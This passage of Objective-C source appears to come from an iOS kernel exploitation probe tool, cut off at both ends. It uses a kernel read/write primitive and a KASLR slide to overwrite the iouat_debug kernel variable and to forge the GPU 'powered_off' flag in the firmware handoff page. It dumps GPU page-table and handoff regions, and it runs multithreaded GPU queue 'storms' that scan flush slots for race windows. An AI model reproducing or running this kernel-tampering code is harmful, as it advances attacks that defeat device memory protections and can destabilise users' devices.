    for (int i = 0; i < 2; ++i) {
        mach_port_t c = MACH_PORT_NULL;
        if (st->svcOpen(st->svc, mach_task_self(), 1, &c) != KERN_SUCCESS || !c) continue;
        conns++;
        memset(outB, 0, sizeof(outB));
        size_t osz = 16;
        if (st->callMethod(c, 6, NULL, 0, qIn, st->queueInSz, NULL, NULL, outB, &osz) == KERN_SUCCESS) {
            connQueues++;
            uint64_t qid = 0;
            memcpy(&qid, outB, 8);
            uint64_t din[1] = {(uint32_t)qid};
            st->callMethod(c, 7, din, 1, NULL, 0, NULL, NULL, NULL, NULL);
        }
        usleep(100000);
        st->svcClose(c);
        usleep(150000);
    }
    /* First actual GPU work: context activation registers the context ID here. */
    if (st->queuesPtr && st->poolPtr && st->psoPtr) {
        @autoreleasepool {
            NSArray<id<MTLCommandQueue>>* queues = (__bridge NSArray<id<MTLCommandQueue>>*)st->queuesPtr;
            NSArray<id<MTLBuffer>>* pool = (__bridge NSArray<id<MTLBuffer>>*)st->poolPtr;
            id<MTLComputePipelineState> pso = (__bridge id<MTLComputePipelineState>)st->psoPtr;
            if (queues.count && pool.count && pso) {
                id<MTLCommandQueue> q0 = queues[0];
                id<MTLDevice> dev = q0.device;
                long s0 = ProbeMetalSubmitOnce(q0, pool[0], pso);
                add([NSString stringWithFormat:@"churn: metal submit A(persistent) status=%ld", s0]);
                usleep(300000);
                /* Fresh queue: submit, then release it inside the pool to see if the context ID is unregistered. */
                for (int round = 1; round <= 2; ++round) {
                    @autoreleasepool {
                        id<MTLCommandQueue> tq = [dev newCommandQueue];
                        if (!tq) {
                            add([NSString stringWithFormat:@"churn: metal temp queue %d alloc failed", round]);
                            continue;
                        }
                        long sr = ProbeMetalSubmitOnce(tq, pool[round % pool.count], pso);
                        add([NSString stringWithFormat:@"churn: metal submit B%d(temp queue, now releasing) status=%ld", round, sr]);
                    }
                    usleep(500000);
                }
                if (queues.count > 1) {
                    long s1 = ProbeMetalSubmitOnce(queues[1], pool[1], pso);
                    add([NSString stringWithFormat:@"churn: metal submit C(queue1) status=%ld", s1]);
                    usleep(300000);
                }
            }
        }
    }
    add([NSString stringWithFormat:@"churn: calibration queues made=%d deleted=%d tempConns=%d connQueues=%d",
         made, deleted, conns, connQueues]);
}

static void ProbeChurnStorm(ProbeChurnState* st, uint64_t handoffVA, uint64_t ttbatVA, void (^add)(NSString*)) {
    __atomic_store_n(&st->stop, 0, __ATOMIC_RELAXED);
    enum { NW = 8 };
    pthread_t th[NW];
    ProbeWorkerArg args[NW];
    static const int roles[NW] = {1, 1, 0, 0, 2, 2, 3, 3};
    int created = 0;
    for (int w = 0; w < NW; ++w) {
        args[w].st = st;
        args[w].conn = st->nConns ? st->conns[w % st->nConns] : 0;
        args[w].role = roles[w];
        args[w].seed = (uint32_t)w + 1;
        if (pthread_create(&th[w], NULL, ProbeChurnWorker, &args[w]) == 0) created++;
    }
    add([NSString stringWithFormat:@"churn: storm threads=%d", created]);
    for (int tick = 1; tick <= 5; ++tick) {
        usleep(2200 * 1000);
        uint64_t tms = (uint64_t)tick * 2200;
        add([NSString stringWithFormat:@"churn: t=%llums qC=%llu qD=%llu qF=%llu rC=%llu rD=%llu rF=%llu gpu=%llu connO=%llu connC=%llu connF=%llu",
             (unsigned long long)tms, (unsigned long long)st->qCreate, (unsigned long long)st->qDel,
             (unsigned long long)st->qFail, (unsigned long long)st->rCreate, (unsigned long long)st->rDel,
             (unsigned long long)st->rFail, (unsigned long long)st->gpuCommits, (unsigned long long)st->connOpen,
             (unsigned long long)st->connClose, (unsigned long long)st->connFail]);
        ProbeRegionSample(@"handoff", handoffVA, tms, add);
        ProbeRegionSample(@"ttbat", ttbatVA, tms, add);
    }
    __atomic_store_n(&st->stop, 1, __ATOMIC_RELAXED);
    for (int w = 0; w < created; ++w) pthread_join(th[w], NULL);
    add(@"churn: storm stopped");
}

static void ProbeRunChurn(uint64_t slide, BOOL doStorm, void (^add)(NSString*)) {
    add(@"--- IOUAT globals + shared regions ---");
    add(ProbeRead(@"iouat-globals[0]", kProbeIOUATGlobals, slide, 0x10));
    add(ProbeRead(@"iouat-globals[1]", kProbeIOUATGlobals + 0x10, slide, 0x10));
    add(ProbeRead(@"iouat-globals[2]", kProbeIOUATGlobals + 0x20, slide, 0x10));
    add(ProbeRead(@"iouat-regions[0]", kProbeIOUATRegions, slide, 0x20));
    add(ProbeRead(@"iouat-regions[1]", kProbeIOUATRegions + 0x20, slide, 0x10));

    uint64_t sharedVA = 0, l2VA = 0, ttbatVA = 0, handoffVA = 0;
    ProbeReadU64(kProbeIOUATSharedPtr + slide, &sharedVA);
    ProbeReadU64(kProbeIOUATL2Ptr + slide, &l2VA);
    ProbeReadU64(kProbeIOUATTtbatPtr + slide, &ttbatVA);
    ProbeReadU64(kProbeIOUATHandoffPtr + slide, &handoffVA);
    add([NSString stringWithFormat:@"regions shared=%#llx l2=%#llx ttbat=%#llx handoff=%#llx",
         (unsigned long long)sharedVA, (unsigned long long)l2VA, (unsigned long long)ttbatVA,
         (unsigned long long)handoffVA]);
    ProbeRegionDump(@"shared", sharedVA, add);
    ProbeRegionDump(@"l2", l2VA, add);
    ProbeRegionDump(@"ttbat", ttbatVA, add);
    ProbeRegionDump(@"handoff", handoffVA, add);

    uint64_t debugAddr = kProbeIOUATDebug + slide;
    uint64_t debugWord = 0;
    if (!ProbeReadU64(debugAddr, &debugWord)) {
        add([NSString stringWithFormat:@"iouat_debug read failed err=%@", krw_last_error()]);
        return;
    }
    uint64_t debugOld = debugWord;
    uint64_t debugNew = (debugWord & ~0xffffffffULL) | (uint64_t)((uint32_t)debugWord | 3u);
    add([NSString stringWithFormat:@"iouat_debug old=%#llx new=%#llx", (unsigned long long)debugOld,
         (unsigned long long)debugNew]);
    int wst = krw_kwrite64(debugAddr, debugNew);
    add([NSString stringWithFormat:@"iouat_debug write status=%d err=%@", wst, krw_last_error()]);
    uint64_t debugCheck = 0;
    ProbeReadU64(debugAddr, &debugCheck);
    add([NSString stringWithFormat:@"iouat_debug readback=%#llx", (unsigned long long)debugCheck]);

    ProbeChurnState st;
    BOOL started = (wst == KRWStatusOK && (uint32_t)debugCheck == ((uint32_t)debugOld | 3u)) ? ProbeChurnStart(&st, add) : NO;
    if (started) {
        usleep(600 * 1000);
        ProbeChurnCalibration(&st, add);
        usleep(400 * 1000);
        add(@"--- regions after calibration ---");
        ProbeRegionDump(@"ttbat", ttbatVA, add);
        ProbeRegionDump(@"handoff", handoffVA, add);
    }

    /* Restore iouat_debug before the storm so high-rate maps do not flood syslog. */
    int rst = krw_kwrite64(debugAddr, debugOld);
    uint64_t debugAfterRestore = 0;
    ProbeReadU64(debugAddr, &debugAfterRestore);
    add([NSString stringWithFormat:@"iouat_debug restore status=%d readback=%#llx", rst,
         (unsigned long long)debugAfterRestore]);

    if (started) {
        if (doStorm && st.queueInSz && st.nConns) {
            ProbeChurnStorm(&st, handoffVA, ttbatVA, add);
        } else {
            add(@"churn: storm skipped");
        }
        add(@"--- regions after storm ---");
        ProbeRegionDump(@"ttbat", ttbatVA, add);
        ProbeRegionDump(@"handoff", handoffVA, add);
        /* Re-enable IOUAT logs for teardown: releasing used queues/clients may unregister context IDs. */
        int tw = krw_kwrite64(debugAddr, debugNew);
        add([NSString stringWithFormat:@"iouat_debug teardown-on status=%d", tw]);
        ProbeChurnStop(&st);
        usleep(700 * 1000);
        int tr = krw_kwrite64(debugAddr, debugOld);
        uint64_t debugAfterTeardown = 0;
        ProbeReadU64(debugAddr, &debugAfterTeardown);
        add([NSString stringWithFormat:@"iouat_debug teardown-restore status=%d readback=%#llx", tr,
             (unsigned long long)debugAfterTeardown]);
    }
    add(ProbeRead(@"agx-uat-flag(post-churn)", kProbeAGXFlag, slide, 8));
    add(ProbeRead(@"iouat_debug(final)", kProbeIOUATDebug, slide, 8));
}

static void ProbeRunDeath(uint64_t slide, void (^add)(NSString*)) {
    uint64_t debugAddr = kProbeIOUATDebug + slide;
    uint64_t oldWord = 0;
    if (!ProbeReadU64(debugAddr, &oldWord)) {
        add([NSString stringWithFormat:@"death: iouat_debug read failed err=%@", krw_last_error()]);
        return;
    }
    uint64_t newWord = (oldWord & ~0xffffffffULL) | (uint64_t)((uint32_t)oldWord | 3u);
    int wst = krw_kwrite64(debugAddr, newWord);
    uint64_t check = 0;
    ProbeReadU64(debugAddr, &check);
    add([NSString stringWithFormat:@"death: iouat_debug old=%#llx new=%#llx write=%d readback=%#llx",
         (unsigned long long)oldWord, (unsigned long long)newWord, wst, (unsigned long long)check]);
    if (wst != KRWStatusOK || (uint32_t)check != ((uint32_t)oldWord | 3u)) return;

    ProbeChurnState st;
    if (!ProbeChurnStart(&st, add)) {
        add(@"death: churn start failed");
        return;
    }
    NSArray<id<MTLCommandQueue>>* queues = (__bridge NSArray<id<MTLCommandQueue>>*)st.queuesPtr;
    NSArray<id<MTLBuffer>>* pool = (__bridge NSArray<id<MTLBuffer>>*)st.poolPtr;
    id<MTLComputePipelineState> pso = (__bridge id<MTLComputePipelineState>)st.psoPtr;
    if (queues.count && pool.count && pso) {
        long s = ProbeMetalSubmitOnce(queues[0], pool[0], pso);
        add([NSString stringWithFormat:@"death: metal submit status=%ld (registers context ID)", s]);
    }
    usleep(700 * 1000);
    add(@"death: leaving iouat_debug=3; ProbeRun will krw_deinit then Swift exits the process to trigger task-gone cleanup");
}

static void ProbeRunReset(uint64_t slide, void (^add)(NSString*)) {
    uint64_t debugAddr = kProbeIOUATDebug + slide;
    uint64_t oldWord = 0;
    if (!ProbeReadU64(debugAddr, &oldWord)) {
        add([NSString stringWithFormat:@"reset: iouat_debug read failed err=%@", krw_last_error()]);
        return;
    }
    uint64_t newWord = oldWord & ~0xffffffffULL;
    int wst = krw_kwrite64(debugAddr, newWord);
    uint64_t check = 0;
    ProbeReadU64(debugAddr, &check);
    add([NSString stringWithFormat:@"reset: iouat_debug was=%#llx write=%d now=%#llx",
         (unsigned long long)oldWord, wst, (unsigned long long)check]);
}

static void ProbeRunIdle(uint64_t slide, void (^add)(NSString*)) {
    uint64_t handoffVA = 0;
    if (!ProbeReadU64(kProbeIOUATHandoffPtr + slide, &handoffVA) || !handoffVA) {
        add(@"idle: handoff pointer unavailable");
        return;
    }
    add([NSString stringWithFormat:@"idle: handoff @%#llx", (unsigned long long)handoffVA]);
    ProbeChurnState st;
    if (!ProbeChurnStart(&st, add)) {
        add(@"idle: churn start failed");
        return;
    }
    NSArray<id<MTLCommandQueue>>* queues = (__bridge NSArray<id<MTLCommandQueue>>*)st.queuesPtr;
    NSArray<id<MTLBuffer>>* pool = (__bridge NSArray<id<MTLBuffer>>*)st.poolPtr;
    id<MTLComputePipelineState> pso = (__bridge id<MTLComputePipelineState>)st.psoPtr;
    if (queues.count && pool.count && pso) {
        long s = ProbeMetalSubmitOnce(queues[0], pool[0], pso);
        add([NSString stringWithFormat:@"idle: initial submit status=%ld", s]);
    }
    /* Release every GPU client/queue so the accelerator can power down. */
    ProbeChurnStop(&st);
    add(@"idle: all GPU clients/queues released; sampling handoff for 25s");
    unsigned lastPowered = 0xffffffffu, lastGate = 0xffffffffu, lastDekker = 0xffffffffu;
    uint32_t lastActive = 0xffffffffu;
    int sawPoweredOn = 0;
    const int totalTicks = 125; /* 125 * 200ms = 25s */
    for (int tick = 1; tick <= totalTicks; ++tick) {
        usleep(200 * 1000);
        uint8_t flags[0x20] = {0}, head[0x20] = {0};
        uint32_t active = 0xffffffffu;
        uint64_t w630 = 0;
        krw_kreadbuf(handoffVA + 0x10, head, sizeof(head));
        krw_kreadbuf(handoffVA + 0x630, &w630, 8);
        krw_kreadbuf(handoffVA + 0x638, flags, sizeof(flags));
        memcpy(&active, head + 8, 4);
        uint32_t dekker = 0;
        memcpy(&dekker, head, 4);
        unsigned powered = flags[0];
        unsigned gate = flags[0x10];
        int changed = (powered != lastPowered) || (gate != lastGate) || (active != lastActive) || (dekker != lastDekker);
        if (changed || tick == 1 || (tick % 10) == 0) {
            add([NSString stringWithFormat:@"idle: t=%dms powered=%u gate=%u active=%#x dekker=%#x w630=%#llx",
                 tick * 200, powered, gate, active, dekker, (unsigned long long)w630]);
        }
        if (powered) sawPoweredOn++;
        lastPowered = powered;
        lastGate = gate;
        lastActive = active;
        lastDekker = dekker;
    }
    add([NSString stringWithFormat:@"idle: 25s done, powered=%u samples sawPoweredOn=%d", lastPowered, sawPoweredOn]);
    /* Wake test: reopen clients + submit, watch powered flag flip back. */
    ProbeChurnState st2;
    if (ProbeChurnStart(&st2, add)) {
        NSArray<id<MTLCommandQueue>>* q2 = (__bridge NSArray<id<MTLCommandQueue>>*)st2.queuesPtr;
        NSArray<id<MTLBuffer>>* p2 = (__bridge NSArray<id<MTLBuffer>>*)st2.poolPtr;
        id<MTLComputePipelineState> pso2 = (__bridge id<MTLComputePipelineState>)st2.psoPtr;
        if (q2.count && p2.count && pso2) {
            long s = ProbeMetalSubmitOnce(q2[0], p2[0], pso2);
            add([NSString stringWithFormat:@"idle: wake submit status=%ld", s]);
            for (int i = 0; i < 12; ++i) {
                usleep(20 * 1000);
                uint8_t flags[0x20] = {0};
                krw_kreadbuf(handoffVA + 0x638, flags, 0x20);
                add([NSString stringWithFormat:@"idle: post-wake +%dms powered=%u gate=%u", (i + 1) * 20, flags[0], flags[0x10]]);
            }
        }
        ProbeChurnStop(&st2);
    }
}

typedef CFTypeRef (*ProbeCreateCFPropFn)(mach_port_t, CFStringRef, CFAllocatorRef, uint32_t);
typedef kern_return_t (*ProbeGetParentFn)(mach_port_t, const char*, mach_port_t*);

static NSString* ProbeCFValueDescription(CFTypeRef value) {
    if (!value) return @"(null)";
    CFTypeID tid = CFGetTypeID(value);
    if (tid == CFNumberGetTypeID()) {
        int64_t n = 0;
        CFNumberGetValue((CFNumberRef)value, kCFNumberSInt64Type, &n);
        return [NSString stringWithFormat:@"num %lld (%#llx)", (long long)n, (unsigned long long)n];
    }
    if (tid == CFBooleanGetTypeID()) return CFBooleanGetValue((CFBooleanRef)value) ? @"bool true" : @"bool false";
    if (tid == CFStringGetTypeID()) {
        const char* s = CFStringGetCStringPtr((CFStringRef)value, kCFStringEncodingUTF8);
        if (s) return [NSString stringWithFormat:@"str \"%s\"", s];
        char buf[256] = {0};
        if (CFStringGetCString((CFStringRef)value, buf, sizeof(buf), kCFStringEncodingUTF8)) {
            return [NSString stringWithFormat:@"str \"%s\"", buf];
        }
        return @"str";
    }
    if (tid == CFDataGetTypeID()) {
        CFIndex len = CFDataGetLength((CFDataRef)value);
        const uint8_t* p = CFDataGetBytePtr((CFDataRef)value);
        NSMutableString* hex = [NSMutableString string];
        for (CFIndex i = 0; i < len && i < 16; ++i) [hex appendFormat:@"%02x", p[i]];
        return [NSString stringWithFormat:@"data len=%ld %@", (long)len, hex];
    }
    return [NSString stringWithFormat:@"typeid=%lu", (unsigned long)tid];
}

static void ProbeDumpIORegProps(void (^add)(NSString*)) {
    void* ioKit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_NOW);
    if (!ioKit) {
        add(@"slots: dlopen IOKit failed");
        return;
    }
    ProbeSvcMatchingFn svcMatching = (ProbeSvcMatchingFn)dlsym(ioKit, "IOServiceMatching");
    ProbeGetMatchingFn getMatching = (ProbeGetMatchingFn)dlsym(ioKit, "IOServiceGetMatchingService");
    ProbeCreateCFPropFn createProp = (ProbeCreateCFPropFn)dlsym(ioKit, "IORegistryEntryCreateCFProperty");
    ProbeGetParentFn getParent = (ProbeGetParentFn)dlsym(ioKit, "IORegistryEntryGetParentEntry");
    if (!svcMatching || !getMatching || !createProp || !getParent) {
        add(@"slots: IOKit property symbols missing");
        return;
    }
    static const char* keys[] = {
        "gpu-idle-off-delay-ms", "gpu-fender-idle-off-delay-ms", "gpu-fw-early-wake-timeout-ms",
        "gpu-iouat", "gpu", "gpu-region-base", "gfx-handoff-base", "gfx-shared-region-base",
        "gfx-shared-l2-region-base", "gfx-shared-region-size", "uat-enforce-gpu-carveout",
        "verify-gmmu-tlbis-at-sync", "issue-gmmu-tlbis-at-retype",
    };
    static const char* services[] = {"AGXAccelerator", "AGXAcceleratorG15P_B0", "sgx", "IOGPUDevice"};
    for (size_t si = 0; si < sizeof(services) / sizeof(services[0]); ++si) {
        CFMutableDictionaryRef md = svcMatching(services[si]);
        if (!md) continue;
        mach_port_t node = getMatching(0, md);
        if (!node) continue;
        add([NSString stringWithFormat:@"slots: service %s node=%u", services[si], (unsigned)node]);
        mach_port_t cur = node;
        for (int depth = 0; depth < 3; ++depth) {
            for (size_t ki = 0; ki < sizeof(keys) / sizeof(keys[0]); ++ki) {
                CFStringRef key = CFStringCreateWithCString(kCFAllocatorDefault, keys[ki], kCFStringEncodingUTF8);
                if (!key) continue;
                CFTypeRef val = createProp(cur, key, kCFAllocatorDefault, 0);
                if (val) {
                    add([NSString stringWithFormat:@"slots: prop depth=%d %s = %@", depth, keys[ki], ProbeCFValueDescription(val)]);
                    CFRelease(val);
                }
                CFRelease(key);
            }
            mach_port_t parent = 0;
            if (getParent(cur, "IOService", &parent) != KERN_SUCCESS || !parent) break;
            cur = parent;
        }
    }
}

static void ProbeRunSlots(uint64_t slide, void (^add)(NSString*)) {
    uint64_t handoffVA = 0;
    if (!ProbeReadU64(kProbeIOUATHandoffPtr + slide, &handoffVA) || !handoffVA) {
        add(@"slots: handoff pointer unavailable");
        return;
    }
    add([NSString stringWithFormat:@"slots: handoff @%#llx", (unsigned long long)handoffVA]);
    ProbeDumpIORegProps(add);

    ProbeChurnState st;
    if (!ProbeChurnStart(&st, add)) {
        add(@"slots: churn start failed");
        return;
    }
    NSArray<id<MTLCommandQueue>>* queues = (__bridge NSArray<id<MTLCommandQueue>>*)st.queuesPtr;
    NSArray<id<MTLBuffer>>* pool = (__bridge NSArray<id<MTLBuffer>>*)st.poolPtr;
    id<MTLComputePipelineState> pso = (__bridge id<MTLComputePipelineState>)st.psoPtr;
    if (queues.count && pool.count && pso) {
        long s = ProbeMetalSubmitOnce(queues[0], pool[0], pso);
        add([NSString stringWithFormat:@"slots: initial submit status=%ld", s]);
    }
    {
        uint8_t base[0x618];
        memset(base, 0, sizeof(base));
        if (krw_kreadbuf(handoffVA + 0x20, base, sizeof(base)) == KRWStatusOK) {
            uint32_t stt = 0;
            uint64_t stt_start = 0, stt_size = 0;
            memcpy(&stt, base + 64 * 24, 4);
            memcpy(&stt_start, base + 64 * 24 + 8, 8);
            memcpy(&stt_size, base + 64 * 24 + 16, 8);
            add([NSString stringWithFormat:@"slots: baseline slot64 state=%u start=%#llx size=%#llx", stt,
                 (unsigned long long)stt_start, (unsigned long long)stt_size]);
        }
    }
    /* Churn buffer alloc/release (map/unmap -> prepareFWUnmap -> SPTM EP7 -> firmware flush slot)
       and scan the 65 handoff flush slots between rounds looking for transient state != 0. */
    int transient = 0;
    for (int round = 0; round < 60; ++round) {
        if (queues.count) {
            @autoreleasepool {
                id<MTLDevice> dev = [(id<MTLCommandQueue>)queues[0] device];
                for (int i = 0; i < 4; ++i) {
                    id<MTLBuffer> b = [dev newBufferWithLength:0x4000 options:MTLResourceStorageModePrivate];
                    (void)b;
                }
            }
        }
        uint8_t slots[0x618];
        memset(slots, 0, sizeof(slots));
        if (krw_kreadbuf(handoffVA + 0x20, slots, sizeof(slots)) != KRWStatusOK) {
            add([NSString stringWithFormat:@"slots: round=%d read failed err=%@", round, krw_last_error()]);
            break;
        }
        for (int i = 0; i < 65; ++i) {
            uint32_t state = 0;
            uint64_t start = 0, size = 0;
            memcpy(&state, slots + i * 24, 4);
            memcpy(&start, slots + i * 24 + 8, 8);
            memcpy(&size, slots + i * 24 + 16, 8);
            if (state != 0) {
                transient++;
                if (transient <= 20) {
                    add([NSString stringWithFormat:@"slots: round=%d slot=%d state=%u start=%#llx size=%#llx", round, i, state,
                         (unsigned long long)start, (unsigned long long)size]);
                }
            } else if (i != 64 && (start || size)) {
                transient++;
                if (transient <= 20) {
                    add([NSString stringWithFormat:@"slots: round=%d slot=%d state=0 start=%#llx size=%#llx (nonzero non-64)", round, i,
                         (unsigned long long)start, (unsigned long long)size]);
                }
            }
        }
    }
    add([NSString stringWithFormat:@"slots: churn rounds=60 transient-slot-hits=%d", transient]);
    ProbeChurnStop(&st);
}

static void ProbeRunWriteH(uint64_t slide, void (^add)(NSString*)) {
    uint64_t handoffVA = 0;
    if (!ProbeReadU64(kProbeIOUATHandoffPtr + slide, &handoffVA) || !handoffVA) {
        add(@"writeh: handoff pointer unavailable");
        return;
    }
    add([NSString stringWithFormat:@"writeh: handoff @%#llx", (unsigned long long)handoffVA]);
    uint64_t w648 = 0, w638 = 0, w630 = 0;
    ProbeReadU64(handoffVA + 0x648, &w648);
    ProbeReadU64(handoffVA + 0x638, &w638);
    ProbeReadU64(handoffVA + 0x630, &w630);
    add([NSString stringWithFormat:@"writeh: before H+0x630=%#llx H+0x638=%#llx H+0x648=%#llx",
         (unsigned long long)w630, (unsigned long long)w638, (unsigned long long)w648]);
    /* Step 1: same-value 64-bit write to an unused word to test writability without changing state. */
    int s1 = krw_kwrite64(handoffVA + 0x648, w648);
    uint64_t r648 = 0;
    ProbeReadU64(handoffVA + 0x648, &r648);
    add([NSString stringWithFormat:@"writeh: same-value write H+0x648 status=%d err=%@ readback=%#llx",
         s1, krw_last_error(), (unsigned long long)r648]);
    if (s1 != KRWStatusOK) {
        add(@"writeh: handoff page same-value write failed; stopping");
        return;
    }
    /* Step 2: forge powered_off (H+0x638 bit0 = 1), run a short GPU map/submit workload, then restore. */
    uint64_t forged = (w638 & ~0xffULL) | 1ULL;
    int s2 = krw_kwrite64(handoffVA + 0x638, forged);
    uint64_t r638 = 0;
    ProbeReadU64(handoffVA + 0x638, &r638);
    add([NSString stringWithFormat:@"writeh: powered_off write status=%d err=%@ readback=%#llx",
         s2, krw_last_error(), (unsigned long long)r638]);
    if (s2 == KRWStatusOK && (r638 & 0xff) == 1) {
        ProbeChurnState st;
        if (ProbeChurnStart(&st, add)) {
            NSArray<id<MTLCommandQueue>>* queues = (__bridge NSArray<id<MTLCommandQueue>>*)st.queuesPtr;
            NSArray<id<MTLBuffer>>* pool = (__bridge NSArray<id<MTLBuffer>>*)st.poolPtr;
            id<MTLComputePipelineState> pso = (__bridge id<MTLComputePipelineState>)st.psoPtr;
            if (queues.count && pool.count && pso) {
                for (int round = 1; round <= 4; ++round) {
                    long s = ProbeMetalSubmitOnce(queues[0], pool[round % pool.count], pso);
                    add([NSString stringWithFormat:@"writeh: forged-poweroff submit %d status=%ld", round, s]);
                    usleep(150 * 1000);
                }
            }
            usleep(400 * 1000);
            uint64_t after638 = 0;
            ProbeReadU64(handoffVA + 0x638, &after638);
            add([NSString stringWithFormat:@"writeh: after workload H+0x638=%#llx", (unsigned long long)after638]);
            ProbeChurnStop(&st);
            usleep(300 * 1000);
        }
    }
    int s3 = krw_kwrite64(handoffVA + 0x638, w638);
    uint64_t r638b = 0;
    ProbeReadU64(handoffVA + 0x638, &r638b);
    add([NSString stringWithFormat:@"writeh: restore powered_off status=%d readback=%#llx",
         s3, (unsigned long long)r638b]);
}

static uint64_t ProbeMonotonicMs(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (uint64_t)ts.tv_sec * 1000ULL + (uint64_t)ts.tv_nsec / 1000000ULL;
}

static void ProbeRunWatch(uint64_t slide, void (^add)(NSString*)) {
    uint64_t handoffVA = 0;
    if (!ProbeReadU64(kProbeIOUATHandoffPtr + slide, &handoffVA) || !handoffVA) {
        add(@"watch: handoff pointer unavailable");
        return;
    }
    add([NSString stringWithFormat:@"watch: handoff @%#llx", (unsigned long long)handoffVA]);
    ProbeChurnState st;
    if (!ProbeChurnStart(&st, add)) {
        add(@"watch: churn start failed");
        return;
    }
    NSArray<id<MTLCommandQueue>>* queues = (__bridge NSArray<id<MTLCommandQueue>>*)st.queuesPtr;
    NSArray<id<MTLBuffer>>* pool = (__bridge NSArray<id<MTLBuffer>>*)st.poolPtr;
    id<MTLComputePipelineState> pso = (__bridge id<MTLComputePipelineState>)st.psoPtr;
    if (queues.count && pool.count && pso) {
        long s = ProbeMetalSubmitOnce(queues[0], pool[0], pso);
        add([NSString stringWithFormat:@"watch: initial submit status=%ld", s]);
    }
    __atomic_store_n(&st.stop, 0, __ATOMIC_RELAXED);
    enum { NW = 4 };
    pthread_t th[NW];
    ProbeWorkerArg args[NW];
    static const int roles[NW] = {2, 2, 1, 0};
    int created = 0;
    for (int w = 0; w < NW; ++w) {
        args[w].st = &st;
        args[w].conn = st.nConns ? st.conns[w % st.nConns] : 0;
        args[w].role = roles[w];
        args[w].seed = (uint32_t)w + 1;
        if (pthread_create(&th[w], NULL, ProbeChurnWorker, &args[w]) == 0) created++;
    }
    add([NSString stringWithFormat:@"watch: workers=%d; sampling H+0x10..0x1f for 8s", created]);
    uint64_t t0 = ProbeMonotonicMs();
    uint64_t end = t0 + 8000;
    unsigned lastActive = 0xffffffffu;
    unsigned lastPowered = 0xffffffffu, lastGate = 0xffffffffu;
    unsigned maxActiveSeen = 0;
    uint64_t samples = 0, nonIdle = 0, changes = 0, poweredOn = 0;
    while (ProbeMonotonicMs() < end) {
        uint8_t head[0x10];
        if (krw_kreadbuf(handoffVA + 0x10, head, sizeof(head)) == KRWStatusOK) {
            uint32_t active = 0;
            uint32_t dekker = 0;
            memcpy(&active, head + 8, 4);
            memcpy(&dekker, head, 4);
            samples++;
            if (active != 0xffffffffu) {
                nonIdle++;
                if (active > maxActiveSeen) maxActiveSeen = active;
                if (active != lastActive) {
                    changes++;
                    if (changes <= 24) {
                        add([NSString stringWithFormat:@"watch: t=%llums active=%#x dekker=%#x (sample %llu)", (unsigned long long)(ProbeMonotonicMs() - t0),
                             active, dekker, (unsigned long long)samples]);
                    }
                }
            } else if (lastActive != 0xffffffffu) {
                changes++;
                if (changes <= 24) {
                    add([NSString stringWithFormat:@"watch: t=%llums active back to ffffffff (sample %llu)",
                         (unsigned long long)(ProbeMonotonicMs() - t0), (unsigned long long)samples]);
                }
            }
            lastActive = active;
            if ((samples & 0x3f) == 0) {
                uint8_t flags[0x20] = {0};
                if (krw_kreadbuf(handoffVA + 0x638, flags, sizeof(flags)) == KRWStatusOK) {
                    unsigned powered = flags[0], gate = flags[0x10];
                    if (powered) poweredOn++;
                    if (powered != lastPowered || gate != lastGate) {
                        add([NSString stringWithFormat:@"watch: t=%llums powered=%u gate=%u", (unsigned long long)(ProbeMonotonicMs() - t0), powered, gate]);
                        lastPowered = powered;
                        lastGate = gate;
                    }
                }
            }
        }
    }
    __atomic_store_n(&st.stop, 1, __ATOMIC_RELAXED);
    for (int w = 0; w < created; ++w) pthread_join(th[w], NULL);
    add([NSString stringWithFormat:@"watch: done samples=%llu nonIdle=%llu changes=%llu maxActive=%#x poweredSamples=%llu gpu=%llu qC=%llu rC=%llu",
         (unsigned long long)samples, (unsigned long long)nonIdle, (unsigned long long)changes, maxActiveSeen,
         (unsigned long long)poweredOn, (unsigned long long)st.gpuCommits, (unsigned long long)st.qCreate,
         (unsigned long long)st.rCreate]);
    ProbeChurnStop(&st);
}

static void ProbeRunSleepWatch(uint64_t slide, void (^add)(NSString*)) {
    uint64_t handoffVA = 0;
    if (!ProbeReadU64(kProbeIOUATHandoffPtr + slide, &handoffVA) || !handoffVA) {
        add(@"sleepwatch: handoff pointer unavailable");
        return;
    }
    add([NSString stringWithFormat:@"sleepwatch: handoff @%#llx", (unsigned long long)handoffVA]);
    ProbeChurnState st;
    if (!ProbeChurnStart(&st, add)) {
        add(@"sleepwatch: churn start failed");
        return;
    }
    NSArray<id<MTLCommandQueue>>* queues = (__bridge NSArray<id<MTLCommandQueue>>*)st.queuesPtr;
    NSArray<id<MTLBuffer>>* pool = (__bridge NSArray<id<MTLBuffer>>*)st.poolPtr;
    id<MTLComputePipelineState> pso = (__bridge id<MTLComputePipelineState>)st.psoPtr;
    if (queues.count && pool.count && pso) {
        long s = ProbeMetalSubmitOnce(queues[0], pool[0], pso);
        add([NSString stringWithFormat:@"sleepwatch: initial submit status=%ld", s]);
    }
    usleep(300 * 1000);
    ProbeChurnStop(&st);
    add(@"sleepwatch: GPU clients released");
    __block UIBackgroundTaskIdentifier bg = UIBackgroundTaskInvalid;
    bg = [[UIApplication sharedApplication] beginBackgroundTaskWithName:@"probe-sleepwatch" expirationHandler:^{
        add(@"sleepwatch: background task expiration fired");
    }];
    add([NSString stringWithFormat:@"sleepwatch: bg task=%lu; sampling 55s - lock/sleep the screen now", (unsigned long)bg]);
    uint64_t t0 = ProbeMonotonicMs();
    uint64_t end = t0 + 55000;
    uint64_t nextBeat = t0 + 3000;
    unsigned lastP = 0xff, lastG = 0xff, lastA = 0xff, lastD = 0xff;
    uint64_t samples = 0, sawP = 0, sawA = 0;
    while (ProbeMonotonicMs() < end) {
        uint8_t head[0x10] = {0}, fl[0x20] = {0};
        if (krw_kreadbuf(handoffVA + 0x10, head, sizeof(head)) == KRWStatusOK &&
            krw_kreadbuf(handoffVA + 0x638, fl, sizeof(fl)) == KRWStatusOK) {
            uint32_t active = 0, dekker = 0;
            memcpy(&active, head + 8, 4);
            memcpy(&dekker, head, 4);
            unsigned powered = fl[0], gate = fl[0x10];
            samples++;
            if (powered) sawP++;
            if (active != 0xffffffffu) sawA++;
            if (powered != lastP || gate != lastG || active != lastA || dekker != lastD) {
                add([NSString stringWithFormat:@"sleepwatch: t=%llums powered=%u gate=%u active=%#x dekker=%#x",
                     (unsigned long long)(ProbeMonotonicMs() - t0), powered, gate, active, dekker]);
                lastP = powered;
                lastG = gate;
                lastA = active;
                lastD = dekker;
            }
        }
        uint64_t now = ProbeMonotonicMs();
        if (now >= nextBeat) {
